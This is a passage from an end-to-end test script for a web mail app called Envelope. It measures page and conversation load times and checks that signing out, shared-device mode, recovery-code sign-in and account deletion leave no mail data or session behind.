  await sure().getByRole('button', { name: 'Continue' }).click();
  await sure().getByRole('alert').waitFor();
  await sure().getByLabel('Recovery code').fill(recovery);
  await sure().getByRole('button', { name: 'Continue' }).click();
  await shown();
  await page.keyboard.press('Escape');
});

// ----- how long things take ----------------------------------------------------------------------------------------------------
group = 7;

const times = {};
/** From a press of the mouse until what it opens is on the screen, as the page itself sees it. */
async function timed(p, what, act) {
  await p.evaluate((what) => {
    const text = (css) => document.querySelector(css)?.textContent.trim();
    const shown = () =>
      what.subject
        ? text('.reader .subject-block h2') === what.subject && [...document.querySelectorAll('.reader iframe')].some((f) => f.contentDocument?.body?.innerText.trim())
        : text('.list h1') === what.folder && ![undefined, what.first].includes(document.querySelector('.list .row')?.id);
    window.shown = new Promise((resolve) => {
      const begin = () => {
        const start = performance.now();
        const look = () => requestAnimationFrame(() => (shown() ? resolve(performance.now() - start) : look()));
        look();
      };
      window.addEventListener('pointerdown', begin, { once: true, capture: true });
    });
  }, what);
  await post('forget-requests');
  await act();
  const late = new Promise((_, no) => setTimeout(() => no(new Error(`never shown: ${JSON.stringify(what)}`)), 15_000));
  return Promise.race([p.evaluate(() => window.shown), late]);
}
/** When a page first showed something; it is told of that a little later. */
const painted = (p) =>
  p.evaluate(
    () =>
      new Promise((r) =>
        new PerformanceObserver((list) => list.getEntriesByName('first-contentful-paint').forEach((e) => r(Math.round(e.startTime)))).observe({ type: 'paint', buffered: true }),
      ),
  );
const middle = (list) => Math.round([...list].sort((a, b) => a - b)[Math.floor(list.length / 2)]);
const LATENCY = 60;

await step(`times, with ${LATENCY} ms to the server and back`, async () => {
  await post('state', { delay: LATENCY });
  const { page: p, context } = await person();
  const size = (kinds) =>
    p.evaluate(async (kinds) => {
      await document.fonts.ready;
      const sizes = performance.getEntriesByType('resource').filter((r) => new RegExp(kinds).test(new URL(r.name).pathname)).map((r) => r.encodedBodySize);
      return Math.round(sizes.reduce((a, b) => a + b, 0) / 1000);
    }, kinds);
  const all = '\\.(js|css|woff2)$';
  await p.goto(url);
  await button('Sign in with a passkey', p).waitFor();
  times['the page to sign in, first visit'] = { ms: await painted(p), kB: await size(all) };
  await p.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }));
  const listed = () =>
    p.evaluate(() => new Promise((r) => {
      const look = () => (document.querySelector('.list .row') ? requestAnimationFrame(() => r(Math.round(performance.now()))) : setTimeout(look, 4));
      look();
    }));
  await p.goto(url);
  times['the inbox, first time on this device'] = { ms: await listed(), kB: await size(all) };
  await quiet(p);
  await p.waitForTimeout(1500);
  const again = [];
  for (let i = 0; i < 3; i++) {
    await p.reload();
    again.push(await listed());
    await p.waitForTimeout(700);
  }
  times['the inbox, again'] = { ms: middle(again) };
  await quiet(p);

  const read = async (n) => {
    const text = await about(n, p);
    const ms = await timed(p, { subject: text }, () => row(n, p).click());
    return { ms, asked: (await commands()).includes('thread') };
  };
  const near = [];
  for (const n of [1, 3, 5, 7]) near.push(await read(n));
  truth(near.every((x) => !x.asked), 'conversations read ahead were asked for');
  times['a conversation read ahead'] = { ms: middle(near.map((x) => x.ms)) };
  const far = [];
  for (let i = 0; i < 3; i++) {
    // Far below what was read ahead.
    await p.locator('.list .row').first().hover();
    await p.mouse.wheel(0, 1300);
    await p.waitForTimeout(400);
    const shown = await p.locator('.list .row').evaluateAll((rows) => rows.findIndex((r) => r.getBoundingClientRect().top > 350));
    far.push(await read(shown));
  }
  truth(far.some((x) => x.asked), 'all of them were read ahead');
  times['a conversation asked for'] = { ms: middle(far.filter((x) => x.asked).map((x) => x.ms)) };

  const open = async (name) => {
    const first = await p.locator('.list .row').first().getAttribute('id');
    const ms = await timed(p, { folder: name, first }, () => p.locator('.sidebar button', { hasText: name }).first().click());
    return { ms, asked: (await commands()).includes('threads') };
  };
  const unseen = [];
  for (const name of ['Hiring', 'Releases', 'Design']) unseen.push(await open(name));
  if (unseen.some((x) => x.asked)) times['a folder asked for'] = { ms: middle(unseen.filter((x) => x.asked).map((x) => x.ms)) };
  const seen = [];
  for (const name of ['Sent', 'All Inboxes', 'Sent', 'All Inboxes']) seen.push(await open(name));
  times['a folder seen before or read ahead'] = { ms: middle(seen.map((x) => x.ms)) };
  await post('state', { delay: 0 });
  await context.close();
});

// ----- going ----------------------------------------------------------------------------------------------------------------------------

const databases = (p = page) => p.evaluate(async () => (await indexedDB.databases()).map((d) => d.name).filter((n) => n.startsWith('envelope-cloud')));

await step('signing out leaves nothing of the mail on the device', async () => {
  truth((await databases()).length > 0, 'nothing was kept on the person’s own device');
  await page.keyboard.press('Control+,');
  await page.locator('.window nav button', { hasText: 'Envelope account' }).click();
  await button('Sign out').click();
  await button('Sign in with a passkey').waitFor();
  same(await databases(), [], 'databases left');
  same(await page.evaluate(() => Object.keys(localStorage).filter((k) => /person/.test(k))), [], 'the person');
  same(await page.evaluate(() => Object.keys(sessionStorage)), [], 'what the tab kept');
  same(await page.evaluate(() => fetch('/api/session').then((r) => r.status)), 401, 'the session');
});

await step('on a shared device nothing is written, and the session ends with the browser', async () => {
  await page.getByRole('checkbox', { name: /This is my own device/ }).uncheck();
  await page.getByText('Nothing is kept here').waitFor();
  await button('Sign in with a passkey').click();
  await row(4).waitFor();
  await row(0).click();
  await page.locator('.reader iframe').first().waitFor();
  await page.waitForTimeout(1500);
  same(await databases(), [], 'databases');
  same(await page.evaluate(() => Object.keys(localStorage).filter((k) => /person/.test(k))), [], 'the person');
  const [cookie] = await context.cookies(url);
  same([cookie.httpOnly, cookie.secure, cookie.sameSite, cookie.expires], [true, true, 'Lax', -1], 'the cookie');
});

await step('the recovery code signs in, too', async () => {
  await page.keyboard.press('Control+,');
  await page.locator('.window nav button', { hasText: 'Envelope account' }).click();
  await button('Sign out').click();
  await button('Use a recovery code').click();
  await page.getByLabel('Recovery code').fill(recovery.toLowerCase().replaceAll('-', ' '));
  await button('Sign in').click();
  await button('Not now').click();
  await row(4).waitFor();
});

await step('the account is deleted only when the word is typed', async () => {
  // What the app asks while it is being deleted is refused.
  expected = /401/;
  await page.keyboard.press('Control+,');
  await page.locator('.window nav button', { hasText: 'Envelope account' }).click();
  await button('Delete account…').click();
  const now = button('Delete forever');
  truth(await now.isDisabled(), 'it can be pressed at once');
  await page.keyboard.type('delete');
  await now.click();
  await button('Create an account').waitFor();
  same((await state()).people, 1, 'people the server knows');
  same(await databases(), [], 'databases left');
});

await step('a session that opens nothing ends at the page to sign in', async () => {
  expected = /401/;
  await page.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }));
  await page.goto(url);
  await row(4).waitFor();
  await post('no-mailbox');
  await button('Create an account').waitFor({ timeout: 20000 });
  same(await page.evaluate(() => fetch('/api/session').then((r) => r.status)), 401, 'the session');
});

for (const problem of problems) console.log(`     ${problem}`);
console.log(`\n${done} ok, ${failed} failed${problems.length ? `, ${problems.length} problems reported by the page` : ''}`);
for (const [what, { ms, kB }] of Object.entries(times)) console.log(`${String(ms).padStart(6)} ms  ${what}${kB ? ` (${kB} kB)` : ''}`);
await browser.close();
server.kill();
process.exit(failed || problems.length ? 1 : 0);
